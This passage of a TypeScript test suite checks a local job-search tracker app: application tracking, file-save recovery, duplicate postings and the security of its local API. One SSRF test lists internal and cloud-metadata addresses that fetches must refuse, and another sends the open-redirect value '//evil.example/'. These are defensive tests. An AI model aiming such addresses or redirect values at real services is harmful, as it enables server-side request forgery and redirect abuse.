  }, 30000);
  test("marking one application applied marks only its own posting, not the others on the same careers page", () => {
    const { readFileSync } = require("node:fs"),
      { join } = require("node:path");
    const seen = {
      seen: {
        a: {
          title: "Graphics Engineer",
          company: "Stripe",
          url: "https://stripe.com/jobs/search?gh_jid=111&utm_source=freehire.me",
          status: "ranked",
        },
        b: { title: "Rendering Engineer", company: "Stripe", url: "https://stripe.com/jobs/search?gh_jid=222", status: "ranked" },
      },
    };
    const r = inRadar(
      {
        "job_search_tracker.csv": HEAD + "2026-12-01,Stripe,,Graphics Engineer,,,drafted,,,,,,https://stripe.com/jobs/search?gh_jid=111,\n",
        "job_scraper/seen_jobs.json": JSON.stringify(seen),
      },
      "s.markApplied(s.rowKeys(s.readTracker().rows)[0]);",
    );
    expect(r.out).toBe("");
    expect(r.ok).toBe(true);
    const after = JSON.parse(readFileSync(join(r.dir, "job_scraper", "seen_jobs.json"), "utf8")).seen;
    expect(after.a.status).toBe("applied");
    expect(after.b.status).toBe("ranked");
  }, 30000);
  test("a tracker that cannot be saved keeps the original documents, and a retry finishes the job", () => {
    const { existsSync, readFileSync, rmSync } = require("node:fs"),
      { join } = require("node:path");
    const r = inRadar(
      {
        "job_search_tracker.csv": HEAD + "2026-12-01,Acme,,Dev,,,drafted,,,,cv/main_acme.tex,cover_letters/cover_acme.tex,,\n",
        "cv/main_acme.tex": "cv",
        "cv/main_acme.pdf": "cv",
        "cover_letters/cover_acme.tex": "cl",
        "job_search_tracker.csv.radar-tmp/blocked": "",
      }, // like Excel holding the file
      "try { s.markApplied(s.rowKeys(s.readTracker().rows)[0]); } catch { console.log('failed'); }",
    );
    expect(r.out.trim()).toBe("failed");
    for (const f of ["cv/main_acme.tex", "cv/main_acme.pdf", "cover_letters/cover_acme.tex"]) expect(existsSync(join(r.dir, f))).toBe(true);
    rmSync(join(r.dir, "job_search_tracker.csv.radar-tmp"), { recursive: true });
    const again = Bun.spawnSync([process.execPath, "-e", `${LOAD} s.markApplied(s.rowKeys(s.readTracker().rows)[0]);`], {
      env: { ...process.env, RADAR_DIR: r.dir },
    });
    expect(again.exitCode).toBe(0);
    const csv = readFileSync(join(r.dir, "job_search_tracker.csv"), "utf8");
    expect(csv).toContain("documents/applications/acme/cv_draft.tex");
    expect(csv).toContain("documents/applications/acme/cover_letter.tex");
    for (const f of ["cv/main_acme.tex", "cv/main_acme.pdf", "cover_letters/cover_acme.tex"])
      expect(existsSync(join(r.dir, f))).toBe(false);
  }, 30000);
  test("a late verdict from Claude does not undo what the person changed meanwhile", () => {
    const { freshVerdicts } = require("./triage");
    const seen: any = { a: { status: "skipped" }, b: { status: "new" }, c: { status: "new" } };
    const batch = [
      { key: "a", status: "new" },
      { key: "b", status: "new" },
    ]; // "a" was dismissed while Claude read it
    const got = freshVerdicts(
      batch,
      [{ key: "a", verdict: "interesting" }, { key: "b", verdict: "maybe" }, { key: "c", verdict: "skip" }, null],
      seen,
    );
    expect(got.map(([, v]: any) => v.key)).toEqual(["b"]);
  });
  test("a search where every board failed is a failure, not an empty result", () => {
    const { boardsFailed } = require("./jobs");
    expect(boardsFailed({ meta: { count: 0, boards: 12, failed: 12 }, results: [] })).toBe("all 12 boards failed");
    expect(boardsFailed({ meta: { count: 3, boards: 12, failed: 2 }, results: [] })).toBe("2 of 12 boards failed");
    expect(boardsFailed({ meta: { count: 0, boards: 12, failed: 0 }, results: [] })).toBeNull();
    expect(boardsFailed({ results: [] })).toBeNull();
  });
  test("the posting reader only goes to public https addresses", async () => {
    const { privateAddress, publicUrl } = require("./posting");
    for (const ip of [
      "127.0.0.1",
      "10.1.2.3",
      "172.20.0.1",
      "192.168.1.1",
      "169.254.169.254",
      "100.64.0.1",
      "0.0.0.0",
      "::1",
      "fd00::1",
      "fe80::1",
      "::ffff:192.168.0.1",
    ])
      expect(privateAddress(ip)).toBe(true);
    for (const ip of ["8.8.8.8", "172.32.0.1", "2a00:1450::1"]) expect(privateAddress(ip)).toBe(false);
    // IPv6 that carries a private IPv4 inside, tunnels and reserved ranges (2026 audit)
    for (const ip of [
      "::127.0.0.1",
      "::7f00:1",
      "64:ff9b::7f00:1",
      "64:ff9b::192.168.0.1",
      "64:ff9b:1::1",
      "2002:7f00:1::",
      "2002:c0a8:101::1",
      "2001:0:4136:e378::1",
      "2001:db8::1",
      "ff02::1",
      "::ffff:7f00:1",
      "198.18.0.1",
      "192.0.0.1",
      "203.0.113.5",
      "999.1.1.1",
      "not-an-ip",
    ])
      expect(privateAddress(ip)).toBe(true);
    for (const ip of ["64:ff9b::8.8.8.8", "2002:808:808::1", "::ffff:8.8.8.8", "2606:4700::1111"]) expect(privateAddress(ip)).toBe(false);
    for (const url of [
      "https://127.0.0.1/",
      "https://localhost:8080/",
      "https://radar.localhost/",
      "https://[::1]/",
      "http://8.8.8.8/",
      "nonsense",
    ])
      expect(await publicUrl(url)).toBe(false);
    expect(await publicUrl("https://8.8.8.8/jobs")).toBe(true);
  });
  test("postings to compare: same title only, at most the limit, and the same answer as comparing every pair", () => {
    const { toCompare } = require("./jobs"),
      { maybeSame, sameAd } = require("./repeats");
    const open: [string, any][] = [];
    for (let i = 0; i < 400; i++)
      open.push([
        `k${i}`,
        {
          title: `Role ${i % 50}`,
          company: `Firm ${i}`,
          location: i % 3 ? "Madrid, Spain" : "Vigo, Spain",
          ...(i % 7 ? {} : { print: [1, 2, 3] }),
        },
      ]);
    const slow = open.filter(([, v]) => !v.print && open.some(([, o]) => o !== v && maybeSame(o, v) && !sameAd(o, v)));
    expect(toCompare(open, 1000).map(([k]: any) => k)).toEqual(slow.map(([k]) => k));
    expect(toCompare(open, 30).map(([k]: any) => k)).toEqual(slow.slice(0, 30).map(([k]) => k));
  });
  test("the local API answers only its own window and other Radars of this person", () => {
    const r = inRadar(
      {},
      `
      const srv = s.startServer(0), u = "http://127.0.0.1:" + srv.port, tok = s.sessionToken(), out = {};
      const st = async (path, init) => (await fetch(u + path, { redirect: "manual", ...init })).status;
      out.anonymous = await st("/api/data");
      out.ping = await st("/api/ping");
      out.page = await st("/");
      out.header = await st("/api/data", { headers: { "x-radar-token": tok } });
      out.wrongKey = await st("/?t=" + "0".repeat(48));
      const first = await fetch(u + "/?t=" + tok, { redirect: "manual" }), cookie = first.headers.get("set-cookie") ?? "";
      out.next = (await fetch(u + "/?t=" + tok + "&next=" + encodeURIComponent("/api/file?path=a.md"), { redirect: "manual" })).headers.get("location"); // the secret never goes on to a page
      // a page for the normal browser: a code that works once (the Mac app asks for it with the secret in a header)
      const hand = (next) => fetch(u + "/api/handoff", { method: "POST", headers: { "x-radar": "1", "x-radar-token": tok, "content-type": "application/json" }, body: JSON.stringify({ next }) });
      const { code } = await (await hand("/api/file?path=a.md")).json(), once = await fetch(u + "/?c=" + code, { redirect: "manual" });
      out.code = [once.status, once.headers.get("location"), (once.headers.get("set-cookie") ?? "").startsWith("radar"), await st("/?c=" + code)];
      out.away = (await hand("//evil.example/")).status;
      out.anonHandoff = await st("/api/handoff", { method: "POST", headers: { "x-radar": "1", "content-type": "application/json" }, body: JSON.stringify({ next: "/api/data" }) });
      out.madeUp = await st("/?c=" + "0".repeat(36));
      out.first = first.status; out.httpOnly = /HttpOnly/.test(cookie) && /SameSite=Strict/.test(cookie);
      out.cookie = await st("/api/data", { headers: { cookie: cookie.split(";")[0] } });
      out.otherPort = await st("/api/data", { headers: { cookie: "radar1=" + tok } });
      out.file = (await Bun.file(require("node:path").join(s.DATA_DIR, "session.token")).text()) === tok;
      srv.stop(true); console.log(JSON.stringify(out));`,
    );
    expect(r.ok).toBe(true);
    expect(JSON.parse(r.out.trim().split("\n").pop()!)).toEqual({
      anonymous: 401,
      ping: 200,
      page: 200,
      header: 200,
      wrongKey: 403,
      next: "/",
      code: [303, "/api/file?path=a.md", true, 403],
      away: 400,
      anonHandoff: 401,
      madeUp: 403,
      first: 303,
      httpOnly: true,
      cookie: 200,
      otherPort: 401,
      file: true,
    });
  }, 30000);
});

test("pausing a search goes through the API and needs the write header", () => {
  const { mkdtempSync } = require("node:fs"),
    { join } = require("node:path");
  const dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-pause-"));
  const code = `const s = await import(${JSON.stringify(import.meta.dir + "/server.ts")});
    const srv = s.startServer(0), u = "http://127.0.0.1:" + srv.port, h = { "x-radar-token": s.sessionToken(), "content-type": "application/json" };
    const post = (x) => fetch(u + "/api/scrape/pause", { method: "POST", headers: { ...h, ...x }, body: JSON.stringify({ labels: ["nothing"], on: true }) });
    const bare = (await post({})).status, ok = await post({ "x-radar": "1" });
    console.log(JSON.stringify({ bare, ok: ok.status, body: await ok.json() })); srv.stop(true);`;
  const run = Bun.spawnSync([process.execPath, "-e", code], { env: { ...process.env, RADAR_DIR: dir }, stderr: "pipe", stdout: "pipe" });
  const out = run.stdout.toString() + run.stderr.toString();
  expect(run.exitCode).toBe(0);
  expect(JSON.parse(out.trim().split("\n").pop()!)).toEqual({ bare: 403, ok: 200, body: { paused: [] } });
}, 30000);

describe("postings already in the tracker", () => {
  const is = trackedMatcher([
    {
      company: "Ubisoft Sofia",
      role: "Gameplay Programmer",
      source: "https://jobs.smartrecruiters.com/Ubisoft2/744000161749429-gameplay-programmer-",
    },
    { company: "Massive Entertainment", role: "Graphics Programmer [Snowdrop]", source: "https://se.linkedin.com/jobs/view/x-4493438526" },
  ]);
  test("same link, tracking parameters aside", () =>
    expect(
      is("Whoever", "Other title", "https://jobs.smartrecruiters.com/Ubisoft2/744000161749429-gameplay-programmer-?utm_source=freehire.me"),
    ).toBe(true));
  test("same title at a company whose name holds the other", () => expect(is("Ubisoft", "Gameplay Programmer")).toBe(true));
  test("a different role at that company is new", () => expect(is("Ubisoft", "Engine Programmer")).toBe(false));
  test("short names do not match by containment", () => expect(is("EA", "Gameplay Programmer")).toBe(false));
});

test("the remote boards are searched once, with every job and where the person lives", () => {
  const cfg = {
    sources: {
      linkedin: { enabled: false, queries: ["graphics programmer", "rendering engineer"], locations: ["Valencia, Spain"] },
      "remote-boards": { enabled: true },
    },
  };
  const t = scrapeTasks(cfg as any, 7).filter(x => x.portal === "remote-boards");
  expect(t.length).toBe(1);
  expect(t[0].args).toEqual([
    "search",
    "-q",
    "graphics programmer|rendering engineer",
    "--from",
    "Valencia, Spain",
    "--jobage",
    "7",
    "--format",
    "json",
  ]);
  expect(
    scrapeTasks({ sources: { ...cfg.sources, "remote-boards": { enabled: false } } } as any, 7).some(x => x.portal === "remote-boards"),
  ).toBe(false);
});

test("the window's change mark: postings changing alone do not make it load everything again", () => {
  const { mkdtempSync } = require("node:fs"),
    { join } = require("node:path");
  const dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-version-"));
  const code = `const s = await import(${JSON.stringify(import.meta.dir + "/server.ts")}), j = await import(${JSON.stringify(import.meta.dir + "/seen.ts")}), st = await import(${JSON.stringify(import.meta.dir + "/store.ts")});
    const srv = s.startServer(0), u = "http://127.0.0.1:" + srv.port, h = { "x-radar-token": s.sessionToken() };
    const v = async () => (await fetch(u + "/api/version", { headers: h })).json();
    const a = await v(); await Bun.sleep(30);
    j.writeSeen({ seen: { k: { title: "T", company: "C", status: "new" } } }); const b = await v(); await Bun.sleep(30);
    st.writeEvents([{ id: "e1", kind: "other" }]); const c = await v();
    const data = await (await fetch(u + "/api/data", { headers: h })).json();
    console.log(JSON.stringify({ jobsOnly: a.version === b.version && a.jobs !== b.jobs, dataToo: b.version !== c.version, same: data.version === c.version && data.jobsVersion === c.jobs }));
    srv.stop(true);`;
  const run = Bun.spawnSync([process.execPath, "-e", code], { env: { ...process.env, RADAR_DIR: dir }, stderr: "pipe", stdout: "pipe" });
  const out = run.stdout.toString() + run.stderr.toString();
  expect(run.exitCode).toBe(0);
  expect(JSON.parse(out.trim().split("\n").pop()!)).toEqual({ jobsOnly: true, dataToo: true, same: true });
}, 30000);

test("what broke half way is told, not left waiting; the list says its version and leaves out what the word filter dropped", () => {
  const { mkdtempSync } = require("node:fs"),
    { join } = require("node:path");
  const dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-half-"));
  const at = (f: string) => JSON.stringify(import.meta.dir + "/" + f);
  const code = `const s = await import(${at("server.ts")}), j = await import(${at("seen.ts")}), st = await import(${at("store.ts")}), p = await import(${at("interview-prep.ts")}), a = await import(${at("apps.ts")});
    const prep = { company: "Acme", role: "Dev", eventId: null, lang: "en", status: "working", startedAt: "", checked: [], chat: { sid: null, turns: [] } };
    st.writeJson(st.DATA_DIR + "/prep.json", { preps: { a: { ...prep, appKey: "a" }, b: { ...prep, appKey: "b", sheet: { summary: "x" } } } });
    const preps = p.readPreps().preps;
    const key = a.addApp({ company: "Acme", role: "Dev", fit: "very high" });
    const base = { company: "C", status: "new", first_seen: st.today() };
    const doc = { seen: { yes: { ...base, title: "One", fit: "medium" }, no: { ...base, title: "Two", fit: "low", status: "skipped" } } };
    j.writeSeen(doc);
    const again = j.readSeen() === doc;
    const srv = s.startServer(0), u = "http://127.0.0.1:" + srv.port, h = { "x-radar-token": s.sessionToken() };
    const jobs = await (await fetch(u + "/api/jobs", { headers: h })).json(), v = await (await fetch(u + "/api/version", { headers: h })).json();
    console.log(JSON.stringify({ a: preps.a.status, b: preps.b.status, why: !!preps.a.error, fit: st.readTracker().rows[0].fit_rating, again, keys: jobs.jobs.map(x => x.key), version: jobs.version === v.jobs }));
    srv.stop(true);`;
  const run = Bun.spawnSync([process.execPath, "-e", code], { env: { ...process.env, RADAR_DIR: dir }, stderr: "pipe", stdout: "pipe" });
  const out = run.stdout.toString() + run.stderr.toString();
  expect(run.exitCode).toBe(0);
  expect(JSON.parse(out.trim().split("\n").pop()!)).toEqual({
    a: "error",
    b: "ready",
    why: true,
    fit: "",
    again: true,
    keys: ["yes"],
    version: true,
  });
}, 30000);
